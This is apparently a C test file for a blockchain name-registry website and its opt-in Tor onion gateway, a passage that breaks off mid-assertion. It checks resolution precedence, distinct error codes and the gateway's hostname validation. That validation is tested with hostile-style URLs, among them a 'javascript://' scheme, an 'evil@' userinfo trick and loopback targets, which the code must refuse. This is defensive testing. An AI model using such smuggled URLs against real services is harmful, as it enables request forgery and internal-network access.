/* Copyright 2026 Rhett Creighton - Apache License 2.0
 *
 * Tests for the ZCL Names HTML site slice
 * (contexts/explorer/controllers/src/name_site_controller.c + contexts/explorer/views/src/name_view.c):
 *   - name→site resolution precedence (onion > url > profile fallback)
 *   - browse index / profile show render
 *   - register POST refusals (missing CSRF, missing PoW)
 *   - the name-bound proof-of-work gate (verify + single-use replay refusal)
 *   - the name_records relationship RPC
 *   - the resolution ERROR TAXONOMY: absent vs malformed vs
 *     registered-but-no-such-target must never collapse into one answer
 *     (docs/spec/power-node-contract.md), at the resolver AND on HTTP
 *   - the on-chain history presentation (registered/changed heights + txids)
 *   - the onion GATEWAY: off by default, hostile-hostname refusal, the
 *     hard size cap, and that relayed bytes are rendered inert
 *
 * Model validation, projection fold (register→update→transfer→renew→expire),
 * and rebuild-from-scratch idempotence are covered by test_znam.c /
 * test_znam_projection.c; this file exercises the request-path surface built
 * on top of them. */

#include "test/test_core.h"
#include "controllers/name_site_controller.h"
#include "controllers/name_controller.h"
#include "controllers/name_resolver.h"
#include "controllers/name_gateway_controller.h"
#include "views/name_gateway_view.h"
#include "views/name_view.h"
#include "models/znam.h"
#include "models/database.h"
#include "rpc/server.h"
#include "json/json.h"
#include "crypto/sha3.h"
#include "net/fast_sync.h"
#include "wallet/wallet.h"
#include "script/standard.h"
#include "validation/main_state.h"
#include "validation/txmempool.h"
#include "coins/coins_view.h"

#include <inttypes.h>
#include <stdio.h>
#include <string.h>

#define TS_CHECK(label, cond)                                             \
    do {                                                                  \
        if (!(cond)) { printf("  FAIL: %s\n", (label)); failures++; }     \
    } while (0)

static bool open_site_db(sqlite3 **db_out, struct node_db *ndb_out)
{
    sqlite3 *db = NULL;
    if (sqlite3_open(":memory:", &db) != SQLITE_OK) return false;
    sqlite3_exec(db,
        "CREATE TABLE znam_names("
        "name TEXT PRIMARY KEY, owner_address TEXT,"
        "target_type INTEGER, target_value TEXT,"
        "reg_txid BLOB, reg_height INTEGER,"
        "last_update_txid BLOB,"
        "expiry_height INTEGER NOT NULL DEFAULT 0)", NULL, NULL, NULL);
    sqlite3_exec(db,
        "CREATE TABLE znam_text_records("
        "name TEXT, key TEXT, value TEXT,"
        "PRIMARY KEY(name,key))", NULL, NULL, NULL);
    sqlite3_exec(db,
        "CREATE TABLE znam_addr_records("
        "name TEXT, coin_type INTEGER, address TEXT,"
        "PRIMARY KEY(name,coin_type))", NULL, NULL, NULL);
    sqlite3_exec(db,
        "CREATE TABLE blocks(height INTEGER,status INTEGER,time INTEGER)",
        NULL, NULL, NULL);
    sqlite3_exec(db, "INSERT INTO blocks VALUES(100,3,0)",
                 NULL, NULL, NULL);
    *db_out = db;
    memset(ndb_out, 0, sizeof(*ndb_out));
    ndb_out->db = db;
    ndb_out->open = true;
    return true;
}

static bool seed_name(struct node_db *ndb, const char *name,
                      uint8_t type, const char *value)
{
    struct znam_entry e;
    memset(&e, 0, sizeof(e));
    snprintf(e.name, sizeof(e.name), "%s", name);
    snprintf(e.owner_address, sizeof(e.owner_address), "t1Owner%s", name);
    e.target_type = type;
    snprintf(e.target_value, sizeof(e.target_value), "%s", value);
    memset(e.reg_txid, 0xAB, 32);          /* non-zero — validator requires it */
    memset(e.last_update_txid, 0xAB, 32);
    e.reg_height = 100;
    e.expiry_height = 210340;
    return db_znam_save(ndb, &e);
}

/* Solve the name-bound register puzzle and format ts/nonce as decimal
 * strings, exactly as the browser/curl client would submit them. */
static void solve_name_pow(const char *name, char ts_out[32], char nonce_out[32])
{
    char ctx[128];
    uint8_t peer[32];
    int n = snprintf(ctx, sizeof(ctx), "znam:register:pow:%s", name);
    sha3_256((const unsigned char *)ctx, (size_t)n, peer);
    struct fast_sync_pow pow;
    memset(&pow, 0, sizeof(pow));
    fast_sync_solve_pow(peer, &pow);
    snprintf(ts_out, 32, "%lld", (long long)pow.timestamp);
    snprintf(nonce_out, 32, "%llu", (unsigned long long)pow.nonce);
}

static int t_redirect_bounds(void)
{
    int failures = 0;
    uint8_t tiny[9];
    const size_t capacities[] = { 1, 2, 8 };
    for (size_t i = 0; i < sizeof(capacities) / sizeof(capacities[0]); i++) {
        size_t cap = capacities[i];
        memset(tiny, 0xA5, sizeof(tiny));
        size_t n = name_site_handle_request("GET", "/n/onionpri", NULL, 0,
                                             tiny, cap);
        TS_CHECK("redirect reports stored bytes", n == cap - 1);
        TS_CHECK("redirect terminates within capacity", tiny[cap - 1] == 0);
        TS_CHECK("redirect preserves guard byte", tiny[cap] == 0xA5);
        TS_CHECK("redirect preserves prefix", memcmp(tiny, "HTTP/1.", cap - 1) == 0);
    }
    tiny[0] = 0xA5;
    TS_CHECK("zero capacity returns zero",
        name_site_handle_request("GET", "/n/onionpri", NULL, 0, tiny, 0) == 0);
    TS_CHECK("zero capacity writes nothing", tiny[0] == 0xA5);
    TS_CHECK("null response returns zero",
        name_site_handle_request("GET", "/n/onionpri", NULL, 0, NULL, 8) == 0);
    return failures;
}

static int t_resolution_precedence(void)
{
    int failures = 0;
    sqlite3 *db = NULL;
    struct node_db ndb;
    if (!open_site_db(&db, &ndb)) return 1;
    rpc_name_set_state(&ndb);

    /* onion via primary target, plus a competing url text record → onion wins */
    TS_CHECK("seed onionpri", seed_name(&ndb, "onionpri", ZNAM_TYPE_ONION,
                                        "aaaa.onion"));
    db_znam_text_save(&ndb, "onionpri", "url", "http://example.com");
    failures += t_redirect_bounds();

    /* onion via explicit text record (primary is a t-addr) → onion still wins */
    TS_CHECK("seed oniontxt", seed_name(&ndb, "oniontxt", ZNAM_TYPE_TADDR,
                                        "t1Addr"));
    db_znam_text_save(&ndb, "oniontxt", "onion", "bbbb.onion");
    db_znam_text_save(&ndb, "oniontxt", "url", "http://nope.com");

    /* url only → redirect to url */
    TS_CHECK("seed urlsite", seed_name(&ndb, "urlsite", ZNAM_TYPE_TADDR,
                                       "t1Addr"));
    db_znam_text_save(&ndb, "urlsite", "url", "https://site.example");

    /* nothing routable → profile page fallback */
    TS_CHECK("seed profonly", seed_name(&ndb, "profonly", ZNAM_TYPE_TADDR,
                                        "t1AddrProfile"));

    uint8_t resp[65536];
    size_t nb;

    nb = name_site_handle_request("GET", "/n/onionpri", NULL, 0, resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("onion primary -> 302", strstr((char *)resp, "302 Found") != NULL);
    TS_CHECK("onion primary Location",
             strstr((char *)resp, "Location: http://aaaa.onion/") != NULL);

    nb = name_site_handle_request("GET", "/n/oniontxt", NULL, 0, resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("onion text beats url",
             strstr((char *)resp, "Location: http://bbbb.onion/") != NULL);

    nb = name_site_handle_request("GET", "/n/urlsite", NULL, 0, resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("url -> 302", strstr((char *)resp, "302 Found") != NULL);
    TS_CHECK("url Location",
             strstr((char *)resp, "Location: https://site.example") != NULL);

    nb = name_site_handle_request("GET", "/n/profonly", NULL, 0, resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("profile fallback 200", strstr((char *)resp, "200 OK") != NULL);
    TS_CHECK("profile shows name", strstr((char *)resp, "profonly") != NULL);
    TS_CHECK("profile shows owner",
             strstr((char *)resp, "t1Ownerprofonly") != NULL);

    /* unknown name → 404 ABSENT */
    nb = name_site_handle_request("GET", "/n/ghost", NULL, 0, resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("unknown -> 404", strstr((char *)resp, "404 Not Found") != NULL);

    /* invalid name (uppercase) → 400 MALFORMED, never a resolution and
     * never the same answer as "absent". */
    nb = name_site_handle_request("GET", "/n/BadName", NULL, 0, resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("invalid name -> 400", strstr((char *)resp, "400 Bad Request") != NULL);

    rpc_name_set_state(NULL);
    sqlite3_close(db);
    return failures;
}

/* ── Error taxonomy ─────────────────────────────────────────────────
 *
 * docs/spec/power-node-contract.md: "Resolution APIs must distinguish
 * absent names, malformed names, and records that exist but lack the
 * requested target type." Three inputs, three verdicts, three HTTP
 * statuses, three machine codes — and none of them equal to another. */
static int t_error_taxonomy(void)
{
    int failures = 0;
    sqlite3 *db = NULL;
    struct node_db ndb;
    struct name_resolution res;
    if (!open_site_db(&db, &ndb)) return 1;
    rpc_name_set_state(&ndb);

    seed_name(&ndb, "payonly", ZNAM_TYPE_TADDR, "t1PayOnly");
    db_znam_addr_save(&ndb, "payonly", ZNAM_TYPE_BTC, "bc1qpay");

    /* ── resolver level ── */
    TS_CHECK("malformed (uppercase)",
             name_resolve(&ndb, "BadName", 0, &res) == NAME_RESOLVE_MALFORMED);
    TS_CHECK("malformed (empty)",
             name_resolve(&ndb, "", 0, &res) == NAME_RESOLVE_MALFORMED);
    TS_CHECK("malformed (NULL)",
             name_resolve(&ndb, NULL, 0, &res) == NAME_RESOLVE_MALFORMED);
    TS_CHECK("malformed does not look anything up", !res.have_entry);

    TS_CHECK("absent",
             name_resolve(&ndb, "nosuchname", 0, &res) == NAME_RESOLVE_ABSENT);
    TS_CHECK("absent has no entry", !res.have_entry);

    TS_CHECK("wrong target type",
             name_resolve(&ndb, "payonly", ZNAM_TYPE_ONION, &res)
                 == NAME_RESOLVE_NO_SUCH_TARGET);
    /* The distinguishing fact: unlike ABSENT, this name HAS an owner, so
     * the caller is told who to ask. */
    TS_CHECK("wrong-target keeps the entry", res.have_entry);
    TS_CHECK("wrong-target names the owner",
             strcmp(res.entry.owner_address, "t1Ownerpayonly") == 0);

    TS_CHECK("right target type resolves",
             name_resolve(&ndb, "payonly", ZNAM_TYPE_TADDR, &res)
                 == NAME_RESOLVE_OK);
    TS_CHECK("secondary address record resolves",
             name_resolve(&ndb, "payonly", ZNAM_TYPE_BTC, &res)
                 == NAME_RESOLVE_OK);
    TS_CHECK("secondary record value", strcmp(res.value, "bc1qpay") == 0);

    TS_CHECK("registry unavailable is not 'absent'",
             name_resolve(NULL, "payonly", 0, &res)
                 == NAME_RESOLVE_REGISTRY_UNAVAILABLE);

    /* The three codes are distinct strings, not three spellings of one. */
    TS_CHECK("codes distinct: malformed vs absent",
             strcmp(name_resolve_status_code(NAME_RESOLVE_MALFORMED),
                    name_resolve_status_code(NAME_RESOLVE_ABSENT)) != 0);
    TS_CHECK("codes distinct: absent vs no-such-target",
             strcmp(name_resolve_status_code(NAME_RESOLVE_ABSENT),
                    name_resolve_status_code(NAME_RESOLVE_NO_SUCH_TARGET)) != 0);
    TS_CHECK("messages distinct: absent vs no-such-target",
             strcmp(name_resolve_status_message(NAME_RESOLVE_ABSENT),
                    name_resolve_status_message(NAME_RESOLVE_NO_SUCH_TARGET)) != 0);
    TS_CHECK("malformed is a 400",
             strcmp(name_resolve_status_http(NAME_RESOLVE_MALFORMED),
                    "400 Bad Request") == 0);
    TS_CHECK("registry-unavailable is a 503",
             strcmp(name_resolve_status_http(NAME_RESOLVE_REGISTRY_UNAVAILABLE),
                    "503 Service Unavailable") == 0);

    /* ── HTTP surface ── */
    uint8_t resp[65536];
    size_t nb;

    nb = name_site_handle_request("GET", "/n/BadName", NULL, 0, resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("http malformed status",
             strstr((char *)resp, "400 Bad Request") != NULL);
    TS_CHECK("http malformed code header",
             strstr((char *)resp, "X-ZCL-Name-Error: NAME_MALFORMED") != NULL);

    nb = name_site_handle_request("GET", "/n/nosuchname", NULL, 0, resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("http absent status", strstr((char *)resp, "404 Not Found") != NULL);
    TS_CHECK("http absent code header",
             strstr((char *)resp, "X-ZCL-Name-Error: NAME_ABSENT") != NULL);

    nb = name_site_handle_request("GET", "/n/payonly?type=onion", NULL, 0,
                                  resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("http wrong-target code header",
             strstr((char *)resp, "X-ZCL-Name-Error: NAME_NO_SUCH_TARGET")
                 != NULL);
    TS_CHECK("http wrong-target names the owner",
             strstr((char *)resp, "t1Ownerpayonly") != NULL);
    TS_CHECK("http wrong-target is not the absent page",
             strstr((char *)resp, "NAME_ABSENT") == NULL);

    nb = name_site_handle_request("GET", "/n/payonly?type=wombat", NULL, 0,
                                  resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("http unknown type code header",
             strstr((char *)resp, "X-ZCL-Name-Error: NAME_TYPE_UNKNOWN")
                 != NULL);

    /* A constrained lookup that DOES resolve is a normal page. */
    nb = name_site_handle_request("GET", "/n/payonly?type=btc", NULL, 0,
                                  resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("http right-type resolves 200",
             strstr((char *)resp, "200 OK") != NULL);

    /* /names/<name> carries the same taxonomy, not a second dialect. */
    nb = name_site_handle_request("GET", "/names/BadName", NULL, 0,
                                  resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("/names malformed code header",
             strstr((char *)resp, "X-ZCL-Name-Error: NAME_MALFORMED") != NULL);

    /* No registry wired at all is a 503, never a 404 — "we cannot look"
     * is not "it is not there". */
    rpc_name_set_state(NULL);
    nb = name_site_handle_request("GET", "/n/payonly", NULL, 0,
                                  resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("http registry-unavailable is 503",
             strstr((char *)resp, "503 Service Unavailable") != NULL);
    TS_CHECK("http registry-unavailable code header",
             strstr((char *)resp, "X-ZCL-Name-Error: NAME_REGISTRY_UNAVAILABLE")
                 != NULL);

    sqlite3_close(db);
    return failures;
}

static int t_active_resolution_targets(void)
{
    int failures = 0;
    sqlite3 *db = NULL;
    struct node_db ndb;
    struct name_resolution res;
    if (!open_site_db(&db, &ndb)) return 1;
    TS_CHECK("seed exact messaging target",
             seed_name(&ndb, "msg-target", ZNAM_TYPE_ZADDR,
                       "zs1ExactMessagingTarget"));
    TS_CHECK("seed exact payment target",
             seed_name(&ndb, "pay-target", ZNAM_TYPE_TADDR,
                       "t1ExactPaymentTarget"));
    TS_CHECK("canonical messaging handle resolves",
             name_resolve_at(&ndb, "@msg-target.zcl", 0, 100, &res) ==
                 NAME_RESOLVE_OK);
    TS_CHECK("messaging target is exact",
             strcmp(res.value, "zs1ExactMessagingTarget") == 0);
    TS_CHECK("messaging proof height is exact",
             res.resolved_height == 100 && res.confirmations == 1);
    TS_CHECK("canonical payment handle resolves",
             name_resolve_at(&ndb, "pay-target.zcl", ZNAM_TYPE_TADDR,
                             100, &res) == NAME_RESOLVE_OK);
    TS_CHECK("payment target is exact",
             strcmp(res.value, "t1ExactPaymentTarget") == 0);
    TS_CHECK("payment target type and height are exact",
             res.matched_type == ZNAM_TYPE_TADDR &&
             res.resolved_height == 100 && res.confirmations == 1);
    sqlite3_close(db);
    return failures;
}

static int t_resolution_refusal_statuses(void)
{
    int failures = 0;
    sqlite3 *db = NULL;
    struct node_db ndb;
    struct name_resolution res;
    if (!open_site_db(&db, &ndb)) return 1;
    TS_CHECK("seed expired name",
             seed_name(&ndb, "expired", ZNAM_TYPE_ZADDR, "zs1Expired"));
    TS_CHECK("seed revoked name",
             seed_name(&ndb, "revoked", ZNAM_TYPE_ZADDR, "zs1Revoked"));
    TS_CHECK("seed legacy name",
             seed_name(&ndb, "legacy", ZNAM_TYPE_ZADDR, "zs1Legacy"));
    TS_CHECK("write revoked tombstone",
             sqlite3_exec(db,
                 "UPDATE znam_names SET target_type=0,target_value='' "
                 "WHERE name='revoked'", NULL, NULL, NULL) == SQLITE_OK);
    TS_CHECK("write legacy lease",
             sqlite3_exec(db,
                 "UPDATE znam_names SET expiry_height=0 WHERE name='legacy'",
                 NULL, NULL, NULL) == SQLITE_OK);
    static const struct {
        const char *handle;
        int64_t height;
        enum name_resolve_status status;
    } cases[] = {
        { "@expired.zcl", 210340, NAME_RESOLVE_EXPIRED },
        { "expired", 99, NAME_RESOLVE_UNCONFIRMED },
        { "legacy", 100, NAME_RESOLVE_UNCONFIRMED },
        { "missing", 100, NAME_RESOLVE_ABSENT },
        { "revoked", 100, NAME_RESOLVE_REVOKED },
        { "@BadName.zcl", 100, NAME_RESOLVE_MALFORMED },
    };
    for (size_t i = 0; i < sizeof(cases) / sizeof(cases[0]); i++) {
        enum name_resolve_status got = name_resolve_at(
            &ndb, cases[i].handle, 0, cases[i].height, &res);
        TS_CHECK("typed resolution refusal", got == cases[i].status);
        TS_CHECK("refusal returns no target",
                 res.matched_type == 0 && res.value[0] == '\0');
    }
    sqlite3_close(db);
    return failures;
}

static int t_resolution_ambiguity_and_tamper(void)
{
    int failures = 0;
    sqlite3 *db = NULL;
    struct node_db ndb;
    struct name_resolution res;
    if (!open_site_db(&db, &ndb)) return 1;
    TS_CHECK("seed conflicting primary",
             seed_name(&ndb, "ambiguous", ZNAM_TYPE_TADDR, "t1Primary"));
    TS_CHECK("seed conflicting secondary",
             db_znam_addr_save(&ndb, "ambiguous", ZNAM_TYPE_TADDR,
                               "t1Secondary"));
    TS_CHECK("conflicting targets are ambiguous",
             name_resolve_at(&ndb, "ambiguous", ZNAM_TYPE_TADDR, 100, &res) ==
                 NAME_RESOLVE_AMBIGUOUS);
    TS_CHECK("ambiguity returns no target",
             res.matched_type == 0 && res.value[0] == '\0');
    TS_CHECK("tamper registration proof",
             sqlite3_exec(db,
                 "UPDATE znam_names SET reg_txid=zeroblob(32) "
                 "WHERE name='ambiguous'", NULL, NULL, NULL) == SQLITE_OK);
    TS_CHECK("tampered proof is rejected",
             name_resolve_at(&ndb, "ambiguous", 0, 100, &res) ==
                 NAME_RESOLVE_REGISTRY_CORRUPT);
    sqlite3_close(db);
    return failures;
}

/* ── name_resolve RPC taxonomy ──────────────────────────────────── */
static int t_resolve_rpc_taxonomy(void)
{
    int failures = 0;
    sqlite3 *db = NULL;
    struct node_db ndb;
    struct rpc_table t;
    if (!open_site_db(&db, &ndb)) return 1;
    rpc_name_set_state(&ndb);
    rpc_table_init(&t);
    register_name_rpc_commands(&t);

    seed_name(&ndb, "rpconly", ZNAM_TYPE_TADDR, "t1Rpc");

    const struct rpc_command *cmd = rpc_table_find(&t, "name_resolve");
    TS_CHECK("name_resolve registered", cmd != NULL);

    static const struct { const char *name; const char *type; const char *code; }
        cases[] = {
        { "BadName",  NULL,      "NAME_MALFORMED" },
        { "ghostname", NULL,     "NAME_ABSENT" },
        { "rpconly",  "onion",   "NAME_NO_SUCH_TARGET" },
        { "rpconly",  "wombat",  "NAME_TYPE_UNKNOWN" },
    };

    for (size_t i = 0; cmd && i < sizeof(cases) / sizeof(cases[0]); i++) {
        struct json_value params = {0}, arg = {0}, targ = {0}, result = {0};
        json_set_array(&params);
        json_set_str(&arg, cases[i].name);
        json_push_back(&params, &arg);
        json_free(&arg);
        if (cases[i].type) {
            json_set_str(&targ, cases[i].type);
            json_push_back(&params, &targ);
            json_free(&targ);
        }
        bool ok = cmd->actor(&params, false, &result);
        const char *code = json_get_str(json_get(&result, "error_code"));
        TS_CHECK("resolve rpc answered", ok);
        TS_CHECK("resolve rpc taxonomy code",
                 code && strcmp(code, cases[i].code) == 0);
        TS_CHECK("resolve rpc says not resolved",
                 json_get(&result, "resolved") &&
                 !json_get_bool(json_get(&result, "resolved")));
        json_free(&params);
        json_free(&result);
    }

    /* Success still carries the record AND names what it resolved to. */
    if (cmd) {
        struct json_value params = {0}, arg = {0}, result = {0};
        json_set_array(&params);
        json_set_str(&arg, "rpconly");
        json_push_back(&params, &arg);
        json_free(&arg);
        bool ok = cmd->actor(&params, false, &result);
        const char *val = json_get_str(json_get(&result, "resolved_value"));
        TS_CHECK("resolve rpc ok", ok);
        TS_CHECK("resolve rpc resolved flag",
                 json_get_bool(json_get(&result, "resolved")));
        TS_CHECK("resolve rpc value", val && strcmp(val, "t1Rpc") == 0);
        TS_CHECK("resolve rpc proof height",
                 json_get_int(json_get(&result, "resolution_height")) == 100 &&
                 json_get_int(json_get(&result, "confirmations")) == 1);
        TS_CHECK("resolve rpc carries history",
                 json_get(&result, "history") != NULL);
        json_free(&params);
        json_free(&result);
    }

    rpc_name_set_state(NULL);
    sqlite3_close(db);
    return failures;
}

/* ── On-chain history presentation ──────────────────────────────── */
static int t_history_presentation(void)
{
    int failures = 0;
    sqlite3 *db = NULL;
    struct node_db ndb;
    struct name_history h;
    if (!open_site_db(&db, &ndb)) return 1;
    rpc_name_set_state(&ndb);

    /* Never changed: reg_txid == last_update_txid (what seed_name writes). */
    seed_name(&ndb, "steady", ZNAM_TYPE_TADDR, "t1Steady");
    struct znam_entry e;
    TS_CHECK("load steady", db_znam_find(&ndb, "steady", &e));
    name_history_load(&ndb, &e, &h);
    TS_CHECK("steady not changed", !h.changed);
    TS_CHECK("steady change height == reg height",
             h.last_change_height == e.reg_height);
    TS_CHECK("steady reg height", h.reg_height == 100);
    TS_CHECK("steady expiry carried", h.expiry_height == 210340);

    /* Changed: a different last_update_txid, and no tx index in this
     * fixture — the height must come back UNKNOWN (-1), never guessed. */
    struct znam_entry c;
    memset(&c, 0, sizeof(c));
    snprintf(c.name, sizeof(c.name), "%s", "moved");
    snprintf(c.owner_address, sizeof(c.owner_address), "%s", "t1OwnerMoved");
    c.target_type = ZNAM_TYPE_ONION;
    snprintf(c.target_value, sizeof(c.target_value), "%s", "moved.onion");
    memset(c.reg_txid, 0x11, 32);
    memset(c.last_update_txid, 0x22, 32);
    c.reg_height = 500;
    c.expiry_height = 610340;
    TS_CHECK("save moved", db_znam_save(&ndb, &c));
    TS_CHECK("confirm moved at its registration height",
             sqlite3_exec(db, "INSERT INTO blocks VALUES(500,3,0)",
                          NULL, NULL, NULL) == SQLITE_OK);
    name_history_load(&ndb, &c, &h);
    TS_CHECK("moved is changed", h.changed);
    TS_CHECK("moved height unknown, not guessed", h.last_change_height == -1);
    TS_CHECK("moved reg txid rendered",
             strncmp(h.reg_txid_hex, "1111", 4) == 0);
    TS_CHECK("moved change txid rendered",
             strncmp(h.last_change_txid_hex, "2222", 4) == 0);

    /* The profile page shows it — this is the whole point of the item:
     * the data existed, the presentation did not. */
    uint8_t resp[65536];
    size_t nb = name_site_handle_request("GET", "/names/moved", NULL, 0,
                                         resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("profile has history card",
             strstr((char *)resp, "On-chain history") != NULL);
    TS_CHECK("profile shows registration height",
             strstr((char *)resp, "block 500") != NULL);
    TS_CHECK("profile links the registration tx",
             strstr((char *)resp, "/explorer/tx/1111") != NULL);
    TS_CHECK("profile links the change tx",
             strstr((char *)resp, "/explorer/tx/2222") != NULL);
    TS_CHECK("profile does not invent a change height",
             strstr((char *)resp, "height not known to this node") != NULL);
    TS_CHECK("profile makes the CA argument",
             strstr((char *)resp, "certificate authority") != NULL);

    nb = name_site_handle_request("GET", "/names/steady", NULL, 0,
                                  resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("unchanged name says so",
             strstr((char *)resp, "none &mdash; the registration") != NULL ||
             strstr((char *)resp, "none — the registration") != NULL);

    rpc_name_set_state(NULL);
    sqlite3_close(db);
    return failures;
}

/* ── Onion gateway ──────────────────────────────────────────────── */

/* A syntactically exact Tor v3 hostname: 56 chars of [a-z2-7] + ".onion". */
#define GW_GOOD_HOST \
    "abcdefghijklmnopqrstuvwxyz234567abcdefghijklmnopqrstuvwx.onion"

static int t_gateway_off_by_default(void)
{
    int failures = 0;
    sqlite3 *db = NULL;
    struct node_db ndb;
    if (!open_site_db(&db, &ndb)) return 1;
    rpc_name_set_state(&ndb);

    unsetenv("ZCL_NAMES_ONION_GATEWAY");
    TS_CHECK("gateway off by default", !name_gateway_enabled());

    /* Off means nothing is dialled, whatever the target looks like. */
    struct name_gateway_result *g = malloc(sizeof(*g));
    TS_CHECK("alloc gateway result", g != NULL);
    if (g) {
        TS_CHECK("fetch refuses while disabled",
                 name_gateway_fetch(GW_GOOD_HOST, g) == NAME_GATEWAY_DISABLED);
        TS_CHECK("disabled fetch dialled nothing", g->body_len == 0);
        free(g);
    }

    /* And /n/<name> keeps the pre-existing 302 exactly. */
    seed_name(&ndb, "gwname", ZNAM_TYPE_ONION, GW_GOOD_HOST);
    uint8_t resp[65536];
    size_t nb = name_site_handle_request("GET", "/n/gwname", NULL, 0,
                                         resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("gateway off -> still a 302",
             strstr((char *)resp, "302 Found") != NULL);
    TS_CHECK("gateway off -> Location is the onion",
             strstr((char *)resp, "Location: http://" GW_GOOD_HOST "/") != NULL);

    rpc_name_set_state(NULL);
    sqlite3_close(db);
    return failures;
}

static int t_gateway_hostname_gate(void)
{
    int failures = 0;
    char host[NAME_GATEWAY_HOST_MAX];

    TS_CHECK("valid v3 host accepted", name_gateway_host_valid(GW_GOOD_HOST));
    TS_CHECK("NULL host refused", !name_gateway_host_valid(NULL));
    TS_CHECK("short host refused", !name_gateway_host_valid("abc.onion"));
    TS_CHECK("v2 host refused",
             !name_gateway_host_valid("abcdefghijklmnop.onion"));
    TS_CHECK("non-onion tld refused",
             !name_gateway_host_valid(
                 "abcdefghijklmnopqrstuvwxyz234567abcdefghijklmnopqrstuvwx.com"));
    /* '1', '8', '9', '0' are not in Tor's base32 alphabet. */
    TS_CHECK("non-base32 char refused",
             !name_gateway_host_valid(
                 "1bcdefghijklmnopqrstuvwxyz234567abcdefghijklmnopqrstuvwx.onion"));
    TS_CHECK("localhost refused", !name_gateway_host_valid("localhost"));

    /* Target → host extraction, the actual hostile-input surface: the
     * target text is on-chain and attacker-chosen. */
    TS_CHECK("bare host extracted",
             name_gateway_host_from_target(GW_GOOD_HOST, host, sizeof(host)) &&
             strcmp(host, GW_GOOD_HOST) == 0);
    TS_CHECK("http scheme stripped",
             name_gateway_host_from_target("http://" GW_GOOD_HOST "/",
                                           host, sizeof(host)) &&
             strcmp(host, GW_GOOD_HOST) == 0);
    TS_CHECK("path and query stripped",
             name_gateway_host_from_target("https://" GW_GOOD_HOST "/a/b?c=d#e",
                                           host, sizeof(host)) &&
             strcmp(host, GW_GOOD_HOST) == 0);
    TS_CHECK("port 80 tolerated",
             name_gateway_host_from_target(GW_GOOD_HOST ":80",
                                           host, sizeof(host)));
    TS_CHECK("other port refused",
             !name_gateway_host_from_target(GW_GOOD_HOST ":8080",
                                            host, sizeof(host)));
    TS_CHECK("javascript scheme refused",
             !name_gateway_host_from_target("javascript://" GW_GOOD_HOST,
                                            host, sizeof(host)));
    TS_CHECK("userinfo refused",
             !name_gateway_host_from_target("http://evil@" GW_GOOD_HOST "/",
                                            host, sizeof(host)));
    TS_CHECK("clearnet host refused",
             !name_gateway_host_from_target("http://example.com/",
                                            host, sizeof(host)));
    TS_CHECK("loopback refused",
             !name_gateway_host_from_target("http://127.0.0.1:80/",
                                            host, sizeof(host)));
    TS_CHECK("empty target refused",
             !name_gateway_host_from_target("", host, sizeof(host)));
    TS_CHECK("refusal clears the output", host[0] == '\0');

    /* Case folding: hostnames are case-insensitive, onion base32 is not
     * uppercase — fold, then validate; never dial an unvalidated string. */
    TS_CHECK("uppercase host folded",
             name_gateway_host_from_target("HTTP://ABCDEFGHIJKLMNOPQRSTUVWXYZ"
                                           "234567ABCDEFGHIJKLMNOPQRSTUVWX"
                                           ".ONION/", host, sizeof(host)) &&
             strcmp(host, GW_GOOD_HOST) == 0);
    return failures;
}

static int t_gateway_enabled_paths(void)
{
    int failures = 0;
    sqlite3 *db = NULL;
    struct node_db ndb;
    if (!open_site_db(&db, &ndb)) return 1;
    rpc_name_set_state(&ndb);

    setenv("ZCL_NAMES_ONION_GATEWAY", "1", 1);
    TS_CHECK("gateway opt-in read", name_gateway_enabled());

    uint8_t resp[65536];
    size_t nb;

    /* A registered target that is NOT an exact v3 onion is refused before
     * anything is dialled — and the visitor is told which rule refused it. */
    seed_name(&ndb, "badtarget", ZNAM_TYPE_ONION, "aaaa.onion");
    nb = name_site_handle_request("GET", "/n/badtarget", NULL, 0,
                                  resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("bad target -> 400", strstr((char *)resp, "400 Bad Request") != NULL);
    TS_CHECK("bad target names the rule",
             strstr((char *)resp, "GATEWAY_BAD_HOST") != NULL);
    TS_CHECK("bad target is not a redirect",
             strstr((char *)resp, "302 Found") == NULL);

    /* A well-formed target with Tor not running: the name still resolved,
     * so the page must say so and hand over the direct link rather than
     * pretending the name is broken. */
    seed_name(&ndb, "goodtarget", ZNAM_TYPE_ONION, GW_GOOD_HOST);
    nb = name_site_handle_request("GET", "/n/goodtarget", NULL, 0,
                                  resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("tor down -> 502", strstr((char *)resp, "502 Bad Gateway") != NULL);
    TS_CHECK("tor down names the reason",
             strstr((char *)resp, "GATEWAY_TOR_UNAVAILABLE") != NULL);
    TS_CHECK("tor down still offers the direct link",
             strstr((char *)resp, "http://" GW_GOOD_HOST "/") != NULL);

    /* No credential-bearing header is ever emitted by this surface. */
    TS_CHECK("no cookie header on the gateway response",
